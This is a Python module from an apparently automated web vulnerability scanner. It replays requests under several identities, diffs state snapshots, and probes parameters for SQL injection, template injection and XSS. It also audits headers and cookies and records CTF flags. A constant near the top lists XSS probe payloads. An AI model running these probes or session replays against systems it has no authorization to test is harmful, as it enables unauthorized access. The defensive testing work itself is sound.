#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""L2 四类通用确定性执行原语。

1. run_multi_actor_replay   —— 多身份/匿名/伪造或旧令牌对照重放
2. run_state_snapshot_diff  —— 写前/写/重放/写后通用快照差分
3. run_param_differential   —— 参数差分（SQLi 布尔 / SSTI 算术 / 畸形报错 / 存储与浏览器 XSS）
4. run_passive_http_audit   —— 响应头 / Cookie 属性 / CORS / 敏感文件 / 目录与配置被动采集

不变量：JSON 解析先校验 dict；先构造并校验 finding 再追加 attempt；统一经 build_assertion_context() 交断言层。
"""
from __future__ import annotations

import copy
import hashlib
import json
import os
import re
import sys
import threading
import time
import types
import urllib.parse
import uuid

_HERE = os.path.dirname(os.path.abspath(__file__))
_ROOT = os.path.dirname(_HERE)
_MVP = os.path.join(_ROOT, "mvp")
for _p in (_HERE, _MVP):
    if _p not in sys.path:
        sys.path.insert(0, _p)

import auth             # noqa: E402
import authz_queue      # noqa: E402
import confidentiality  # noqa: E402
import contracts        # noqa: E402
import evidence_assert  # noqa: E402
import l0_recon as _l0  # noqa: E402
import l2_guards        # noqa: E402
import outputs          # noqa: E402
import ownership        # noqa: E402
import rate_breaker as _rate_breaker  # noqa: E402
import state            # noqa: E402
import tools            # noqa: E402

_SEC_HEADERS = (
    "x-frame-options", "content-security-policy", "x-content-type-options",
    "referrer-policy", "strict-transport-security", "permissions-policy",
)
_SQLI_NEUTRAL = "parallaxdsqlineutral"
_XSS_CANDIDATES = (
    ("event_attribute", "<img src=x onerror=alert(1)>"),
    ("svg_onload", "<svg onload=alert(1)>"),
    ("case_bypass", "<ScRiPt>alert(1)</ScRiPt>"),
    ("body_event", "<body onpageshow=alert(1)>"),
)


def _safe_json_loads(raw):
    if not raw or not isinstance(raw, str):
        return None
    try:
        return json.loads(raw)
    except (ValueError, TypeError):
        return None


def _lower_headers(headers):
    if not headers or not hasattr(headers, "items"):
        return {}
    return {str(k).lower(): str(v) for k, v in headers.items()}


def _extract_set_cookies(resp):
    import slot_asserts as _sa
    raw_obj = getattr(resp, "raw", None)
    raw_hdrs = getattr(raw_obj, "headers", None) if raw_obj is not None else None
    vals = list(raw_hdrs.getlist("Set-Cookie") or ()) if (raw_hdrs is not None and hasattr(raw_hdrs, "getlist")) else []
    if not vals:
        hdrs = getattr(resp, "headers", None) or {}
        sc = hdrs.get("Set-Cookie") or hdrs.get("set-cookie")
        vals = sc if isinstance(sc, list) else ([sc] if isinstance(sc, str) else [])
    out = []
    for v in vals:
        if isinstance(v, str) and v.strip():
            out.extend(_sa._split_set_cookie_header(v))
    return out


def _actor_from_resolved(identity_id, resolved, auth_mode="stateless_or_none"):
    iid = str(identity_id or "anonymous")
    return {
        "identity_id": iid,
        "is_anonymous": iid == "anonymous",
        "role": resolved["role"],
        "role_source": resolved["role_source"],
        "team": resolved["team"],
        "team_source": resolved["team_source"],
        "echo_suppressed": bool(resolved.get("echo_suppressed")),
        "principal_verified": bool(resolved.get("verified")),
        "conflicts": resolved["conflicts"],
        "auth_mode": str(auth_mode or "stateless_or_none"),
        "claims": resolved["claims"],
    }


def _actor_dict(identity_id, runtime, *, origin=None):
    iid = str(identity_id or "anonymous")
    rt = runtime if isinstance(runtime, dict) else {}
    auth_cap = rt.get("auth_cap") if isinstance(rt.get("auth_cap"), dict) else {}
    auth_ctx = rt.get("auth_context") if isinstance(rt.get("auth_context"), dict) else {}
    task_auth = rt.get("task_auth") if isinstance(rt.get("task_auth"), dict) else None
    ident_rec = auth.select_identity_record(
        iid, task_auth=task_auth, auth_context=auth_ctx, origin=origin,
    )
    return _actor_from_resolved(iid, auth.resolve_principal(ident_rec or {}), auth_cap.get("mode"))


def _confidentiality_baseline_enabled():
    """默认保密基线注入开关（默认开启；FX_CONFIDENTIALITY_BASELINE=0 关闭）。"""
    return os.environ.get("FX_CONFIDENTIALITY_BASELINE", "1") != "0"


def _cookie_applies_to_url(cookie_dict, req_url):
    """判断一条会话 Cookie 在域/路径/协议上是否会随 req_url 发送。"""
    if not isinstance(cookie_dict, dict) or not req_url:
        return True
    import slot_asserts as _sa
    try:
        sp = urllib.parse.urlsplit(str(req_url))
    except ValueError:
        return True
    scheme = (sp.scheme or "http").lower()
    host = (sp.hostname or "").lower()
    path = sp.path or "/"
    if cookie_dict.get("secure") and scheme != "https":
        return False
    dom = str(cookie_dict.get("domain") or "").strip().lstrip(".").lower()
    if dom and host and not _sa._domain_matches(dom, host):
        return False
    cpath = str(cookie_dict.get("path") or "/").strip() or "/"
    if not _sa._cookie_path_matches_req(cpath, path):
        return False
    return True


def _absorb_cookie_items(raw_by_name, order, items):
    """合并 Cookie 列表（保留既有 httponly/secure/samesite/domain/path 属性，仅补齐缺失字段）。"""
    for c in items or ():
        if isinstance(c, dict) and c.get("name"):
            cname = str(c["name"]).strip()
            if not cname:
                continue
            if cname not in raw_by_name:
                raw_by_name[cname] = dict(c)
                order.append(cname)
            else:
                cur = raw_by_name[cname]
                for k in ("httponly", "secure", "samesite", "domain", "path"):
                    if cur.get(k) in (None, "", False) and c.get(k) not in (None, "", False):
                        cur[k] = c.get(k)
        elif isinstance(c, str) and c.strip():
            cname = c.split("=", 1)[0].strip()
            if cname and cname not in raw_by_name:
                raw_by_name[cname] = {"name": cname}
                order.append(cname)


def _classify_auth_scheme(auth_val="", api_key_val=""):
    """由 Authorization / API-Key 请求头值归类认证方案（永不保留凭据原值）。"""
    av = str(auth_val or "").strip()
    if av:
        la = av.lower()
        return True, ("Bearer" if la.startswith("bearer ") else ("Basic" if la.startswith("basic ") else "other"))
    if str(api_key_val or "").strip():
        return True, "api-key"
    return False, ""


def _enrich_assertion_context(ctx, task, *, default_baseline_factory=None, baseline_enabled=True, profile=None, flag_regex=None):
    """统一向 AssertionContext 注入任务级治理策略、默认保密基线与 profile/flag_regex。"""
    if isinstance(task, dict):
        for opt_key in (
            "authorization_basis", "confidentiality_baseline", "delegation",
            "config_baseline",
        ):
            val = task.get(opt_key)
            if val is not None and (opt_key != "authorization_basis" or val):
                ctx[opt_key] = val
        ab = task.get("authorization_basis")
        has_explicit_conf = (
            isinstance(ab, dict)
            and str(ab.get("kind") or ab.get("basis_kind") or "").strip() == "baseline_confidentiality"
        )
        if (
            default_baseline_factory is not None
            and "confidentiality_baseline" not in task
            and "confidentiality_baseline" not in ctx
            and not has_explicit_conf
            and baseline_enabled
        ):
            ctx["confidentiality_baseline"] = default_baseline_factory()
            ctx["confidentiality_baseline_source"] = "default"
    if profile and "profile" not in ctx:
        ctx["profile"] = profile
    if flag_regex and "flag_regex" not in ctx:
        ctx["flag_regex"] = flag_regex
    return ctx


def _merged_actor_cookies(actor_id, runtime):
    """合并 identities（保留 httponly/samesite 完整属性）与 sessions 中的 Cookie 元数据。"""
    rt = runtime if isinstance(runtime, dict) else {}
    task_auth = rt.get("task_auth") if isinstance(rt.get("task_auth"), dict) else {}
    auth_ctx = rt.get("auth_context") if isinstance(rt.get("auth_context"), dict) else {}
    sessions = task_auth.get("sessions") if isinstance(task_auth.get("sessions"), dict) else {}
    sess = sessions.get(actor_id) if isinstance(sessions.get(actor_id), dict) else {}
    raw_by_name, order = {}, []
    for src in (task_auth.get("identities"), auth_ctx.get("identities")):
        for ident in (src or ()):
            if isinstance(ident, dict) and ident.get("identity_id") == actor_id:
                id_sess = ident.get("session") if isinstance(ident.get("session"), dict) else {}
                _absorb_cookie_items(raw_by_name, order, id_sess.get("cookies"))
    _absorb_cookie_items(raw_by_name, order, sess.get("cookies"))
    return [raw_by_name[n] for n in order]


def _pick_session_cookie_flags(cookies_list):
    """从候选 Cookie 列表中筛选最应核查的会话 Cookie 属性（排除非会话 Cookie，且优先未受 SameSite 保护者）。"""
    import slot_asserts as _sa
    session_cookies = []
    for c in cookies_list or ():
        if not (isinstance(c, dict) and c.get("name")):
            continue
        cname = str(c["name"]).strip()
        if not cname or cname.lower() in _sa._NON_SESSION_COOKIES:
            continue
        session_cookies.append((cname, c, _sa._is_session_cookie(cname)))
    if not session_cookies:
        return [], {}

    def _rank(item):
        _cname, c, is_known_sess = item
        ss = str(c.get("samesite") or "").strip().lower()
        protected = ss in ("strict", "lax")
        # 优先：明确会话 Cookie 名，且优先未配置 SameSite=Strict/Lax（避免受保护兄弟 Cookie 遮蔽脆弱会话 Cookie）
        return (0 if is_known_sess else 1, 0 if not protected else 1)

    best_name, best_c, _ = min(session_cookies, key=_rank)
    flags = {
        "name": best_name,
        "httponly": bool(best_c.get("httponly")),
        "secure": bool(best_c.get("secure")),
        "samesite": best_c.get("samesite"),
        "domain": best_c.get("domain") or "",
        "path": best_c.get("path") or "/",
    }
    return [cname for cname, _, _ in session_cookies], flags


def _session_cookies_for(actor_id, runtime, req_url=""):
    """提取当前主体会话的 Cookie 名（不传原值）与属性摘要，排除非会话 Cookie 并优先最脆弱会话 Cookie。"""
    cookies_list = _merged_actor_cookies(actor_id, runtime)
    applicable = [
        c for c in cookies_list
        if isinstance(c, dict) and c.get("name") and (not req_url or _cookie_applies_to_url(c, req_url))
    ]
    cookie_names = {str(c["name"]).strip(): "<present>" for c in applicable if str(c["name"]).strip()}
    _sess_names, session_flags = _pick_session_cookie_flags(applicable)
    return cookie_names, session_flags


def _extract_auth_presented_for_ctx(actor_id, req_headers, cookie_names, resp, runtime):
    """提取请求头层面的认证载体事实标记（兼容 CaseInsensitiveDict，永不落秘密原值）。"""
    ap = getattr(resp, "auth_presented", None) if resp is not None else None
    if isinstance(ap, dict):
        return {
            "has_cookie": bool(ap.get("has_cookie")),
            "has_authorization": bool(ap.get("has_authorization")),
            "scheme": str(ap.get("scheme") or ""),
        }
    req_obj = getattr(resp, "request", None) if resp is not None else None
    wire_hdrs = getattr(req_obj, "headers", None) if req_obj is not None else None
    has_wire = wire_hdrs is not None and hasattr(wire_hdrs, "items")
    low = _lower_headers(wire_hdrs) if has_wire else {}
    for k, v in (req_headers or {}).items():
        low.setdefault(str(k).lower(), str(v))
    has_auth, scheme = _classify_auth_scheme(
        low.get("authorization"), low.get("x-api-key") or low.get("x-auth-token")
    )
    has_cookie = bool((low.get("cookie") or "").strip()) if has_wire else bool((low.get("cookie") or "").strip() or cookie_names)
    if not has_auth and not has_wire and actor_id and actor_id != "anonymous":
        rt = runtime if isinstance(runtime, dict) else {}
        task_auth = rt.get("task_auth") if isinstance(rt.get("task_auth"), dict) else {}
        auth_ctx = rt.get("auth_context") if isinstance(rt.get("auth_context"), dict) else {}
        sessions = task_auth.get("sessions") if isinstance(task_auth.get("sessions"), dict) else {}
        sess = sessions.get(actor_id) if isinstance(sessions.get(actor_id), dict) else {}
        s_low = _lower_headers(sess.get("headers") if isinstance(sess.get("headers"), dict) else {})
        has_auth, scheme = _classify_auth_scheme(
            s_low.get("authorization"), s_low.get("x-api-key") or s_low.get("x-auth-token")
        )
        if not has_auth:
            for ident in (task_auth.get("identities") or auth_ctx.get("identities") or ()):
                if isinstance(ident, dict) and ident.get("identity_id") == actor_id:
                    id_sess = ident.get("session") if isinstance(ident.get("session"), dict) else {}
                    bearer = id_sess.get("bearer")
                    if isinstance(bearer, str) and bearer and bearer != "<redacted>":
                        has_auth, scheme = True, "Bearer"
                    break
    return {"has_cookie": bool(has_cookie), "has_authorization": bool(has_auth), "scheme": scheme}


def _build_ctx(task, *, actor_id="anonymous", req_method="GET", req_url="", req_headers=None,
               req_body=None, resp=None, baseline=None, contrast=None,
               differential=None, snapshots=None, runtime=None, extra=None):
    import slot_asserts as _sa
    rt = runtime or {}
    hdrs = _lower_headers(getattr(resp, "headers", None) if resp is not None else {})
    set_cookies = _extract_set_cookies(resp) if resp is not None else []
    body_text = (getattr(resp, "text", None) or "") if resp is not None else ""
    st = getattr(resp, "status_code", None) if resp is not None else None
    cookie_names, session_flags = _session_cookies_for(actor_id, rt, req_url=req_url)
    session_only_names = [n for n in cookie_names if n.lower() not in _sa._NON_SESSION_COOKIES]
    auth_presented = _extract_auth_presented_for_ctx(actor_id, req_headers, cookie_names, resp, rt)
    req_cookies_sent = dict(cookie_names) if auth_presented["has_cookie"] else {}
    merged_extra = dict(extra or {}) if isinstance(extra, dict) else {}
    if session_only_names and "session_cookie_names" not in merged_extra:
        merged_extra["session_cookie_names"] = session_only_names
    if session_flags and "session_cookie_flags" not in merged_extra:
        merged_extra["session_cookie_flags"] = session_flags
    if "cookie_session" not in merged_extra:
        merged_extra["cookie_session"] = bool(session_only_names)
    req_origin = contracts.url_origin(req_url) if req_url else ""
    ctx = evidence_assert.build_assertion_context(
        task=task,
        actor=_actor_dict(actor_id, rt, origin=req_origin),
        request={
            "method": req_method,
            "url": req_url,
            "headers": dict(req_headers or {}),
            "cookies": req_cookies_sent,
            "auth_presented": auth_presented,
            "body": req_body,
        },
        response={
            "status": st,
            "headers": hdrs,
            "set_cookies": set_cookies,
            "content_type": hdrs.get("content-type", ""),
            "body": body_text,
        },
        baseline=baseline,
        contrast=contrast,
        differential=differential,
        snapshots=snapshots,
        extra=merged_extra or None,
    )
    rt_dict = runtime if isinstance(runtime, dict) else {}
    return _enrich_assertion_context(
        ctx,
        task,
        default_baseline_factory=confidentiality.default_baseline,
        baseline_enabled=_confidentiality_baseline_enabled(),
        profile=rt_dict.get("profile"),
        flag_regex=rt_dict.get("flag_regex"),
    )


def _emit_t2_enabled():
    """T2 finding 发布开关（默认开启；关闭只抑制发布，attempt 仍记录 T2）。"""
    return os.environ.get("FX_ASSERT_EMIT_T2", "1") != "0"


def _verdict_attempt_fields(verdict):
    """verdict → attempt 的断言契约字段（供各原语直接更新）。"""
    v = verdict if isinstance(verdict, dict) else {}
    out = {
        "assert_tier": v.get("tier"),
        "assert_terminal": bool(v.get("terminal", True)),
        "assert_missing": list(v.get("missing") or []),
        "assert_proposition": dict(v.get("proposition") or {}),
        "assert_supported": bool(v.get("supported")),
        "assert_passed": bool(v.get("passed")),
        "assert_reason": str(v.get("reason") or ""),
    }
    if v.get("authz_lane"):
        out["authz_lane"] = v["authz_lane"]
    if v.get("authz_capped_to_t2"):
        out["authz_capped_to_t2"] = True
    if v.get("ctf_flag_matched"):
        out["ctf_flag_matched"] = True
    if v.get("ctf_flag_value"):
        out["ctf_flag_value"] = str(v["ctf_flag_value"])
    return out


def _pin_task_resource(verdict, endpoint):
    """把 verdict 的命题资源钉在任务端点上。

    参数差分会在探测请求里改写 query（SQLi 注入值）或片段；若命题直接
    记录请求后的 URL，同一任务会因每轮探测值不同而生成不同 finding_id。
    命题描述的是任务端点上的问题，探测输入属于观察细节。
    """
    if not isinstance(verdict, dict):
        return verdict
    prop = verdict.get("proposition")
    if not isinstance(prop, dict):
        prop = {}
        verdict["proposition"] = prop
    if endpoint:
        prop["resource"] = str(endpoint)
    return verdict


def _project_assert_fields(att, finding=None):
    """把五档 verdict 投影到 attempt / finding 的公共字段。
    未显式写 tier 时按 passed/supported 推断（T3/T1/unimplemented），显式值一律保留。
    执行错误（transport_error 等）不产生等级结论：tier=None、terminal=False。
    """
    if att.get("assert_error"):
        att.setdefault("assert_tier", None)
        att.setdefault("assert_terminal", False)
        att.setdefault("assert_missing", [])
        att.setdefault("assert_proposition", {})
        att.setdefault("assert_supported", False)
        att.setdefault("assert_passed", False)
        att.setdefault("assert_state", "not_evaluated")
        return att
    tier = att.get("assert_tier")
    if tier not in evidence_assert.VERDICT_TIERS:
        if att.get("assert_passed"):
            tier = evidence_assert.TIER_T3
        elif att.get("assert_supported"):
            tier = evidence_assert.TIER_T1
        else:
            tier = evidence_assert.TIER_UNIMPLEMENTED
        att["assert_tier"] = tier
    att.setdefault("assert_terminal", True)
    att.setdefault("assert_missing", [])
    att.setdefault("assert_proposition", {})
    att.setdefault("assert_supported", tier != evidence_assert.TIER_UNIMPLEMENTED)
    att.setdefault("assert_passed", tier == evidence_assert.TIER_T3)
    if tier in evidence_assert.TIER_TO_ASSERT_STATE:
        att["assert_state"] = evidence_assert.TIER_TO_ASSERT_STATE[tier]
    if isinstance(finding, dict):
        f_tier = finding.get("tier") if finding.get("tier") in evidence_assert.VERDICT_TIERS else tier
        finding.setdefault("tier", f_tier)
        finding.setdefault("assert_supported", f_tier != evidence_assert.TIER_UNIMPLEMENTED)
        finding.setdefault("assert_passed", f_tier == evidence_assert.TIER_T3)
        finding.setdefault("missing", list(att.get("assert_missing") or []) if f_tier != evidence_assert.TIER_T3 else [])
        finding.setdefault("proposition", dict(att.get("assert_proposition") or {}))
        if f_tier == evidence_assert.TIER_T3:
            finding.setdefault("confidence", "confirmed")
        elif f_tier == evidence_assert.TIER_T2:
            finding.setdefault("confidence", "needs_validation")
            finding.setdefault("review_state", "needs_confirm")
    return att


_T2_ATTACK_LABELS = {
    "unauth_access": "未授权访问",
    "idor": "水平/对象越权（IDOR）",
    "func_authz": "垂直功能越权",
    "auth_bypass": "认证绕过",
    "sensitive_file": "敏感/备份文件暴露",
    "cookie_flags": "会话 Cookie 安全属性缺失",
    "csrf": "跨站请求伪造（CSRF）",
    "sqli": "SQL 注入",
    "xss": "XSS（跨站脚本）",
    "ssti": "服务端模板注入",
    "upload": "文件上传",
    "state_change": "业务状态变更",
    "mass_assignment": "批量赋值（Mass Assignment）",
    "stale_session": "撤销/注销后旧会话重放",
}


def _suspected_finding(task, *, attack, endpoint, method, reason, verdict,
                       evidence_ref, evidence_refs, body, request_body=None,
                       source="harness:multi_actor_replay"):
    """构造 T2 suspected finding；缺观察/证据指针/缺项时返回 None。"""
    missing = [str(x) for x in (verdict.get("missing") or []) if str(x).strip()]
    if not evidence_ref or not missing:
        return None
    prop = dict(verdict.get("proposition") or {})
    prop.setdefault("principal", str(task.get("identity_id") or "anonymous"))
    prop.setdefault("action", str(method or "GET").upper())
    # T2 与同任务 T3 必须用同一资源（任务端点）；探测 URL 只进观察。
    prop["resource"] = str(endpoint or prop.get("resource") or "")
    prop.setdefault("expected", None)
    observed = prop.get("observed") or verdict.get("observation") or reason
    prop["observed"] = str(observed or "")
    label = _T2_ATTACK_LABELS.get(str(attack or "").strip().lower(), str(attack or "finding"))
    title = "%s（%s）：%s（待核实：%s）" % (
        label, attack or "finding", endpoint or "", missing[0][:60])
    return {
        "task_id": task.get("task_id"),
        "attack": attack,
        "endpoint": endpoint,
        "target": endpoint,
        "method": method,
        "title": title[:220],
        "model_evidence": str(body or "")[:600],
        "request": {"method": method, "url": endpoint, "body": request_body},
        "response_short": str(body or "")[:200],
        "evidence_ref": evidence_ref,
        "evidence_refs": list(dict.fromkeys(evidence_refs or [])),
        "source": source,
        "tier": evidence_assert.TIER_T2,
        **({"authz_lane": verdict["authz_lane"]} if verdict.get("authz_lane") else {}),
        "confidence": "needs_validation",
        "assert_passed": False,
        "assert_supported": True,
        "assert_reason": reason,
        "proposition": prop,
        "missing": missing,
        "review_state": "needs_confirm",
        "outputs": {},
    }


def _t2_finding_for(task, verdict, *, attack, endpoint, method, reason,
                    evidence_ref, evidence_refs, body, request_body=None, source=""):
    """按结构化 verdict 决定是否发布 T2；开关关闭时只留 attempt。"""
    if not isinstance(verdict, dict) or verdict.get("tier") != evidence_assert.TIER_T2:
        return None
    if not _emit_t2_enabled() or not task.get("task_id"):
        return None
    return _suspected_finding(
        task, attack=attack, endpoint=endpoint, method=method, reason=reason,
        verdict=verdict, evidence_ref=evidence_ref, evidence_refs=evidence_refs,
        body=body, request_body=request_body, source=source)


def _append_attempt(att, attempts_out):
    if attempts_out is not None:
        att["attempt_no"] = len(attempts_out) + 1
        attempts_out.append(_project_assert_fields(att))


def _is_valid_finding(finding):
    return isinstance(finding, dict) and bool(finding.get("task_id")) and bool(finding.get("title"))


def _finalize_finding_and_attempts(task, finding_builder, pending_attempts, attempts_out):
    """原子提交顺序：先在内存中完整构造并校验 finding，再追加 attempts。"""
    finding = finding_builder()
    if not _is_valid_finding(finding):
        return None
    if attempts_out is not None and pending_attempts:
        base_no = len(attempts_out)
        for idx, att in enumerate(pending_attempts, 1):
            att["attempt_no"] = base_no + idx
            _project_assert_fields(att, finding)
            attempts_out.append(att)
    return finding


def _commit_confirmed_finding(
    task, pending_attempts, attempts_out, *, attack, endpoint, method, title,
    model_evidence, request, response_short, evidence_ref, evidence_refs,
    source, reason, verdict=None, target=None, outputs_dict=None, extra_fields=None,
):
    """统一构造并原子落盘 T3 确认 finding（避免 14 处手工重复拼装契约字段）。"""
    v = verdict if isinstance(verdict, dict) else {}

    def _build():
        rec = {
            "task_id": task["task_id"],
            "attack": attack,
            "endpoint": endpoint,
            "target": endpoint if target is None else target,
            "method": method,
            "title": str(title)[:220],
            "model_evidence": str(model_evidence or "")[:600],
            "request": request,
            "response_short": str(response_short or "")[:200],
            "evidence_ref": evidence_ref,
            "evidence_refs": list(evidence_refs or []),
            "source": source,
            "confidence": "confirmed",
            "assert_passed": True,
            "assert_supported": True,
            "assert_reason": reason,
            "outputs": dict(outputs_dict or {}),
        }
        if v:
            rec["tier"] = v.get("tier")
            rec["proposition"] = dict(v.get("proposition") or {})
            rec["missing"] = list(v.get("missing") or [])
            if v.get("authz_lane"):
                rec["authz_lane"] = v["authz_lane"]
            if v.get("ctf_flag_matched"):
                rec["ctf_flag_matched"] = True
            if v.get("ctf_flag_value"):
                rec["ctf_flag_value"] = str(v["ctf_flag_value"])
                if rec["ctf_flag_value"] not in rec["model_evidence"]:
                    rec["model_evidence"] = (
                        f"{rec['model_evidence'][:440]}\n[CTF Flag] {rec['ctf_flag_value']}"
                        if rec["model_evidence"]
                        else f"[CTF Flag] {rec['ctf_flag_value']}"
                    )[:600]
        if extra_fields:
            rec.update(extra_fields)
        return rec

    return _finalize_finding_and_attempts(task, _build, pending_attempts, attempts_out)


def _jwt_role_from_headers(hdrs):
    """从请求头 Bearer JWT 中离线提取 role / is_admin 声明。"""
    if not isinstance(hdrs, dict):
        return "", False
    authz = next((str(v).strip() for k, v in hdrs.items() if str(k).lower() == "authorization"), "")
    if authz.lower().startswith("bearer "):
        parts = authz.split(None, 1)[1].strip().split(".")
        if len(parts) == 3:
            pl = evidence_assert._b64url_json(parts[1])
            if isinstance(pl, dict):
                return str(pl.get("role") or "").strip().lower(), (pl.get("is_admin") is True)
    return "", False


def _iter_materialised_origin_identities(auth_ctx, ep_origin, *, include_derived=True, check_sess_origin=True):
    """枚举同源已验证（或热补/派生）身份并物化其 headers 与 cookies。"""
    if not ep_origin or not isinstance(auth_ctx, dict):
        return
    allowed_sources = ("human-hot-inject", "derived-artifact") if include_derived else ("human-hot-inject",)
    for item in auth_ctx.get("identities") or ():
        if not isinstance(item, dict):
            continue
        if not include_derived and item.get("source") == "derived-artifact":
            continue
        iid = str(item.get("identity_id") or "").strip()
        if not iid or iid == "anonymous":
            continue
        if contracts.url_origin(str(item.get("origin") or auth_ctx.get("origin") or "")) != ep_origin:
            continue
        if not (auth._is_verified_record(item.get("verified")) or item.get("source") in allowed_sources):
            continue
        sess_obj = item.get("session") if isinstance(item.get("session"), dict) else {}
        if check_sess_origin and sess_obj.get("origin") and contracts.url_origin(str(sess_obj.get("origin"))) != ep_origin:
            continue
        try:
            hdrs_m, cookies_m = auth.materialise(sess_obj)
        except (AttributeError, KeyError, TypeError):
            continue
        yield iid, item, (hdrs_m or {}), (cookies_m or [])


_READBACK_JSON_URL_KEYS = (
    "url", "location", "read_url", "readback_url", "view_url", "href", "path", "redirect",
)
_READBACK_HTML_HREF_RE = re.compile(r"""<a\b[^>]*\bhref\s*=\s*["']([^"'#\s]{1,200})["']""", re.I)


def extract_response_readback_urls(endpoint, *, status=None, headers=None, body="",
                                   allow_static=False):
    """从写响应的 Location 头、JSON URL 字段或 HTML 链接中提取同源回读 URL（零靶场词）。

    allow_static=True 供文件上传回读使用：上传产物天然是静态扩展名，不能按静态资源过滤。
    """
    ep = tools.normalize_url(endpoint or "")
    ep_origin = contracts.url_origin(ep)
    if not ep or not ep_origin:
        return []
    out, seen = [], set()

    def _add(raw):
        if not isinstance(raw, str) or not raw.strip():
            return
        clean = raw.strip().split("#", 1)[0].strip()
        if not clean or contracts.has_placeholders(clean):
            return
        try:
            cand = urllib.parse.urljoin(ep, clean)
        except ValueError:
            return
        if contracts.url_origin(cand) != ep_origin:
            return
        cand_norm = tools.normalize_url(cand)
        cpath = contracts.url_path(cand_norm)
        if (not allow_static and contracts.STATIC_EXT_RE.search(cpath)
                and not cpath.lower().endswith((".html", ".htm"))):
            return
        if cand_norm and cand_norm not in seen:
            seen.add(cand_norm)
            out.append(cand_norm)

    hdrs = _lower_headers(headers) if isinstance(headers, dict) else {}
    loc = hdrs.get("location")
    if loc:
        _add(loc)
    parsed = _safe_json_loads(body) if isinstance(body, str) and body.lstrip().startswith("{") else None
    if isinstance(parsed, dict):
        for k in _READBACK_JSON_URL_KEYS:
            _add(parsed.get(k))
        for nest_k in ("data", "item", "result", "comment", "record", "file", "upload", "attachment"):
            sub = parsed.get(nest_k)
            if isinstance(sub, dict):
                for k in _READBACK_JSON_URL_KEYS:
                    _add(sub.get(k))
    elif isinstance(body, str) and "<a" in body.lower():
        for href in _READBACK_HTML_HREF_RE.findall(body)[:12]:
            _add(href)
    return out


def discover_readback_candidates(task, endpoint, *, write_resp=None, runtime=None,
                                 allow_static=False):
    """按优先级汇总同源写后回读候选 URL：响应指针 → 任务显式声明 → L0 同源展示页 → 父路径/自路径。"""
    ep = tools.normalize_url(endpoint or "")
    ep_origin = contracts.url_origin(ep)
    if not ep or not ep_origin:
        return []
    out, seen = [], set()

    def _add(u):
        if not isinstance(u, str) or not u.strip():
            return
        nu = tools.normalize_url(u.strip().split("#", 1)[0])
        if not nu or contracts.has_placeholders(nu):
            return
        if contracts.url_origin(nu) != ep_origin:
            return
        if nu not in seen:
            seen.add(nu)
            out.append(nu)

    if write_resp is not None:
        w_hdrs = dict(getattr(write_resp, "headers", None) or {})
        w_body = getattr(write_resp, "text", None) or ""
        w_st = getattr(write_resp, "status_code", None)
        for u in extract_response_readback_urls(
                ep, status=w_st, headers=w_hdrs, body=w_body, allow_static=allow_static):
            _add(u)

    explicit_urls, _from_rb = contracts.resolve_explicit_readback_urls(task, ep)
    for u in explicit_urls:
        _add(u)

    # 从 L0 已采集端点中寻找同源非 JSON 展示页（共享对象 ID 或共享末段资源名词）
    l0_eps = None
    if isinstance(runtime, dict):
        l0_eps = runtime.get("l0_endpoints")
        if l0_eps is None and runtime.get("rundir"):
            try:
                import state as _state
                l0_eps = _state.read(runtime["rundir"], "l0")
            except Exception:                                     # noqa: BLE001
                l0_eps = None
    if isinstance(l0_eps, list):
        ep_segs = [s for s in contracts.url_path(ep).split("/") if s]
        ep_ids = {s for s in ep_segs if contracts.looks_like_object_id(s)}
        ep_leaf = next((s.lower() for s in reversed(ep_segs) if not contracts.looks_like_object_id(s)), "")
        for item in l0_eps:
            if not isinstance(item, dict):
                continue
            im = str(item.get("method") or "GET").upper()
            iu = str(item.get("url") or "").strip()
            if im not in ("GET", "VIEW") or not iu or contracts.url_origin(iu) != ep_origin:
                continue
            if im != "VIEW" and (item.get("json_like") or "json" in str(item.get("content_type") or "").lower()):
                continue
            ipath = contracts.url_path(iu)
            if not allow_static and contracts.STATIC_EXT_RE.search(ipath):
                continue
            isegs = [s for s in ipath.split("/") if s]
            if not isegs:
                continue
            i_ids = {s for s in isegs if contracts.looks_like_object_id(s)}
            if ep_ids and (ep_ids & i_ids):
                _add(iu)
            elif ep_leaf and len(ep_leaf) >= 3 and isegs[-1].lower() == ep_leaf:
                _add(iu)

    inferred = _infer_readback_url(task, ep)
    if inferred:
        _add(inferred)
    ep_parts = urllib.parse.urlsplit(ep)
    ep_path = ep_parts.path.rstrip("/")
    if "/" in ep_path.lstrip("/"):
        ep_parent = ep_path.rsplit("/", 1)[0]
        if ep_parent and ep_parent != ep_path:
            _add(urllib.parse.urlunsplit((ep_parts.scheme, ep_parts.netloc, ep_parent, "", "")))
    _add(ep.split("?", 1)[0])
    return out


def _read_snapshot_text(req_fn, audit_fn, rundir, url, source):
    """通用只读快照抓取（兼容 HTML 与 JSON），供非严格 JSON 状态回读场景使用。"""
    if not url or req_fn is None:
        return "", None, "", ""
    try:
        r = req_fn("GET", url, timeout=10, allow_redirects=False)
    except Exception:                                             # noqa: BLE001
        return "", None, "", ""
    body = r.text or ""
    st = getattr(r, "status_code", None)
    ct = _lower_headers(getattr(r, "headers", None)).get("content-type", "")
    ref, _ln, _lp = audit_fn(
        rundir, method="GET", url=url, status=st, body=body[:2000],
        identity=getattr(r, "identity_used", None), source=source,
    )
    return body, st, ref or "", ct


def _contract_value(task, key, default=""):
    rc = task.get("request_contract") if isinstance(task, dict) and isinstance(
        task.get("request_contract"), dict) else {}
    val = rc.get(key)
    return val if val not in (None, "") else default


def _flatten_form_field_value(v):
    if isinstance(v, bool):
        return "true" if v else "false"
    if isinstance(v, (dict, list, tuple)):
        return json.dumps(v, ensure_ascii=False, default=str)
    return "" if v is None else str(v)


def _multipart_files_for_contract(contract):
    """为 multipart 伴随文本字段探针生成无害占位文件域（零真实载荷）。"""
    rc = contract if isinstance(contract, dict) else {}
    fields = contracts.sanitize_param_names(rc.get("file_fields") or (), max_items=4)
    if not fields and rc.get("has_file_input") is True:
        fields = ["file"]
    files = {}
    for fld in fields:
        files[fld] = (f"parallax_probe_{fld}.txt", b"parallax_placeholder", "text/plain")
    return files


def _write_request_variants(task, payload):
    """按请求契约生成写请求编码候选：multipart / JSON / urlencoded 表单（必要时一次安全回退）。"""
    task = task if isinstance(task, dict) else {}
    if isinstance(payload, list):
        arr_payload = copy.deepcopy(payload)
        return [("json", {"json": arr_payload},
                 json.dumps(arr_payload, ensure_ascii=False, default=str))]
    payload = dict(payload) if isinstance(payload, dict) else {}
    rc = task.get("request_contract") if isinstance(task.get("request_contract"), dict) else {}
    ct = str(_contract_value(task, "content_type", "")).lower()
    form_first = bool(
